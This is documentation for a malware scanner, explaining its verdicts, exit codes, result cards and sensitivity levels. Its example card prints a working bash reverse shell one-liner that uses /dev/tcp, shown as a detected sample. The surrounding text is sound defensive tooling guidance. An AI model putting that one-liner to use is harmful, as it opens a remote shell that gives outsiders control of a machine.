# Understanding results

Atomdrift Scan never asks you to take its word for a verdict: every flagged
file comes with the lines of code that earned it.

## Verdicts

| Verdict | What it means | Exit code |
| --- | --- | --- |
| **Benign** | Not flagged at your sensitivity level. That is [not proof the file is safe](how-it-works.md#limits). | `0` |
| **Suspicious** | The file would be hostile at a higher sensitivity level than yours, or the rules found severe behavior the model did not flag. Have a person look. | `2` |
| **Hostile** | The file is hostile at your sensitivity level, or matches a known-bad file. | `1` |
| **Dual-use** | A reviewer ruled these exact bytes legitimate, but capable of misuse. | `2` |

The most severe verdict wins: one hostile file in a tree exits `1` no matter
what else is in it.

## Reading a card

Every flagged file gets a card:

```text
  ●  test.sh
     Hostile 91% · Bash interactive reverse shell with stdin redirection
     c58733f3af55494ea3c4be25510ec303e38e9cae25180ac8252665f9395080f0 · 40 B

        1 │ bash -i >& /dev/tcp/192.0.2.1/4444 0>&1
          ╰ Bash interactive reverse shell with stdin redirection
```

Read it top-down:

1. **What the file is**: its path, and its type when atomscan knows it.
2. **What it is judged to be**: the verdict, a percentage, and one sentence
   saying why.
3. **The digest to search for**: the SHA-256, and the file's size.
4. **The proof**: the source lines that matched, each with the behavior a
   rule identified beneath it.

A dependency or archive member that contributed to the verdict gets a card of
its own, one level in.

### The percentage

The percentage shows how far the model leans toward hostile. It is scaled for
display, so don't treat it as a probability. For a calibrated number, read
`fires_at` in the [JSON output](JSON.md#reading-fires_at).

A mark in place of the percentage means Atomdrift OpenHash settled the verdict:

- `✓`: confirmed, or labelled by a reviewer
- `↑`: raised above the local verdict
- `↓`: lowered below the local verdict

[Privacy and network behavior](privacy.md#atomdrift-openhash) explains when
OpenHash is asked, and how to turn it off.

## When a file is flagged

1. **Don't run it.**
2. **Read the evidence.** Each line names a file, a line number, and a
   behavior.
3. **Ask whether that behavior belongs.** A reverse shell has no business in
   a logging library. Raw sockets are what you expect from a network scanner.
4. **If it doesn't belong, remove it** and work out how it got there. Keep
   the SHA-256: it identifies the exact bytes to anyone you report it to.
5. **If it's a published package, tell the registry.**
6. **If atomscan got it wrong, tell us.** See
   [It flagged a tool I trust](FAQ.md#it-flagged-a-tool-i-trust-why).

atomscan reports; it will not quarantine or delete anything.

## Accepting a known finding

atomscan has no allow-list, and no way to suppress a finding, yet. If it
flags something you have checked and trust:

- **report it**, so the rule gets fixed for everyone: see
  [It flagged a tool I trust](FAQ.md#it-flagged-a-tool-i-trust-why)
- **gate at a lower sensitivity level**, such as `-0`, where fewer legitimate
  files are flagged
- **keep the exception in your pipeline**: `-f json` gives you the SHA-256
  and the decision for every file

## Choose the sensitivity

`-0` through `-9` set the sensitivity level. The default, 5, uses the model's
recommendation; each level up flags more files, malware and legitimate alike,
and each level down flags fewer. `--fpr N` sets a false-positive-rate level
instead: `N` false positives per 100 million benign files, whatever the model
recommends. [Choose a sensitivity level](INTEGRATION.md#choose-a-sensitivity-level)
has the numbers and a worked example.
